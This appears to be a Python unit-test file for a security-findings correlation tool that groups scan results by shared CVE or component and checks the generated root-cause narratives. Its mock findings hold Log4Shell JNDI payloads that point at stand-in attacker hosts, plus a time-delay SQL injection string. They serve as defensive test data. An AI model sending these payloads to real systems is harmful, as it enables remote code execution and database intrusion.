import unittest
import random
from ai_advisory.models import (
    RootCauseType,
    CorrelationCluster,
    CorrelationReport,
)
from ai_advisory.correlation.similarity import (
    compute_pairwise_similarity,
    compute_cve_similarity,
    compute_component_similarity,
)
from ai_advisory.correlation.clusterer import FindingClusterer
from ai_advisory.correlation.pipeline import CorrelationPipeline


class TestFindingCorrelation(unittest.TestCase):

    def setUp(self):
        self.clusterer = FindingClusterer(similarity_threshold=0.65)
        self.pipeline = CorrelationPipeline(clusterer=self.clusterer)

        self.mock_log4j_findings = [
            {
                "id": "SEC-001",
                "title": "Remote Code Execution via Apache Log4j JNDI Lookup",
                "category": "CVE",
                "severity": "CRITICAL",
                "cve_id": "CVE-2021-44228",
                "cvss_score": 10.0,
                "asset": "auth.corp.internal",
                "component": "log4j-core:2.14.1",
                "endpoint": "POST /api/v1/auth/login",
                "evidence": {"payload": "${jndi:ldap://attacker.com/exploit}"}
            },
            {
                "id": "SEC-002",
                "title": "Log4j JNDI Injection in Billing Search",
                "category": "CVE",
                "severity": "CRITICAL",
                "cve_id": "CVE-2021-44228",
                "cvss_score": 10.0,
                "asset": "billing.corp.internal",
                "component": "log4j-core:2.14.1",
                "endpoint": "GET /api/v1/invoices/search",
                "evidence": {"header": "X-Api-Version: ${jndi:ldap://evil.com/x}"}
            },
            {
                "id": "SEC-003",
                "title": "Unauthenticated Log4Shell Vulnerability in Internal Gateway",
                "category": "CVE",
                "severity": "CRITICAL",
                "cve_id": "CVE-2021-44228",
                "cvss_score": 10.0,
                "asset": "gateway.corp.internal",
                "component": "log4j-core:2.14.0",
                "endpoint": "GET /healthz",
                "evidence": {"payload": "${jndi:dns://attacker.com}"}
            }
        ]

        self.mock_diverse_findings = [
            {
                "id": "SEC-SQLI",
                "title": "Blind SQL Injection in Product Search",
                "category": "SQL Injection",
                "severity": "CRITICAL",
                "asset": "catalog.store.internal",
                "endpoint": "GET /api/catalog/search?sort=price",
                "evidence": {"payload": "'; WAITFOR DELAY '0:0:5'--"}
            },
            {
                "id": "SEC-TLS",
                "title": "Deprecated TLS 1.0 with Weak 3DES Ciphers",
                "category": "Cryptographic & SSL/TLS Issues",
                "severity": "MEDIUM",
                "asset": "checkout.store.internal",
                "endpoint": "443/tcp",
                "evidence": {"cipher": "TLS_RSA_WITH_3DES_EDE_CBC_SHA"}
            },
            {
                "id": "SEC-SECRET",
                "title": "Plaintext Production AWS Secret Keys Committed in Config",
                "category": "Secret Leak",
                "severity": "HIGH",
                "asset": "github.internal/corp/payment-service",
                "component": "src/main/resources/application.properties",
                "evidence": {"key": "AKIAIOSFODNN7EXAMPLE"}
            }
        ]

    def test_same_cve_clusters_together(self):
        """Verify identical CVE across multiple assets collapses into 1 single root-cause cluster."""
        report = self.clusterer.cluster_findings(self.mock_log4j_findings)
        self.assertEqual(report.total_raw_findings, 3)
        self.assertEqual(report.total_clusters, 1)

        cluster = report.clusters[0]
        self.assertEqual(cluster.cve_id, "CVE-2021-44228")
        self.assertEqual(cluster.root_cause_type, RootCauseType.SHARED_VULNERABLE_PACKAGE)
        self.assertEqual(len(cluster.affected_assets), 3)
        self.assertEqual(set(cluster.finding_ids), {"SEC-001", "SEC-002", "SEC-003"})
        self.assertAlmostEqual(report.noise_reduction_percentage, 66.7, places=1)

    def test_dissimilar_findings_separate(self):
        """Verify completely unrelated flaws (SQLi vs TLS vs Secret Leak) remain in separate clusters."""
        report = self.clusterer.cluster_findings(self.mock_diverse_findings)
        self.assertEqual(report.total_raw_findings, 3)
        self.assertEqual(report.total_clusters, 3)
        self.assertEqual(report.noise_reduction_percentage, 0.0)

    def test_same_component_multiple_flaws(self):
        """Verify distinct findings on the same component cluster together."""
        findings = [
            {
                "id": "SEC-SPRING-1",
                "title": "Spring Framework Data Binding Flaw",
                "category": "CVE",
                "severity": "HIGH",
                "cve_id": "CVE-2022-22965",
                "component": "spring-core:5.3.17",
                "asset": "api.corp.internal"
            },
            {
                "id": "SEC-SPRING-2",
                "title": "Spring Framework Denial of Service",
                "category": "CVE",
                "severity": "MEDIUM",
                "cve_id": "CVE-2022-22968",
                "component": "spring-core:5.3.17",
                "asset": "api.corp.internal"
            }
        ]
        report = self.clusterer.cluster_findings(findings)
        self.assertEqual(report.total_clusters, 1)
        self.assertEqual(report.clusters[0].affected_component, "spring-core:5.3.17")

    def test_deterministic_reproducibility(self):
        """Verify 100% identical clustering regardless of input order."""
        combined = list(self.mock_log4j_findings) + list(self.mock_diverse_findings)
        baseline = self.clusterer.cluster_findings(combined)

        for _ in range(20):
            shuffled = list(combined)
            random.shuffle(shuffled)
            result = self.clusterer.cluster_findings(shuffled)
            self.assertEqual(result.total_clusters, baseline.total_clusters)
            self.assertEqual(
                [c.finding_ids for c in result.clusters],
                [c.finding_ids for c in baseline.clusters]
            )

    def test_pipeline_with_narratives(self):
        """Verify full correlation pipeline attaches schema-valid root-cause narratives."""
        combined = list(self.mock_log4j_findings) + list(self.mock_diverse_findings)
        report = self.pipeline.correlate_sync(combined, generate_narratives=True)

        self.assertEqual(report.total_raw_findings, 6)
        self.assertEqual(report.total_clusters, 4)  # 1 Log4j cluster (3 items) + 3 diverse singletons

        # Verify cluster CORR-001 has narrative
        log4j_cluster = report.clusters[0]
        self.assertIsNotNone(log4j_cluster.narrative)
        self.assertTrue(len(log4j_cluster.narrative.root_cause_summary) > 20)
        self.assertTrue(len(log4j_cluster.narrative.unified_remediation_strategy) > 20)
        self.assertIn("log4j", log4j_cluster.narrative.shared_mechanism.lower())


if __name__ == "__main__":
    unittest.main()

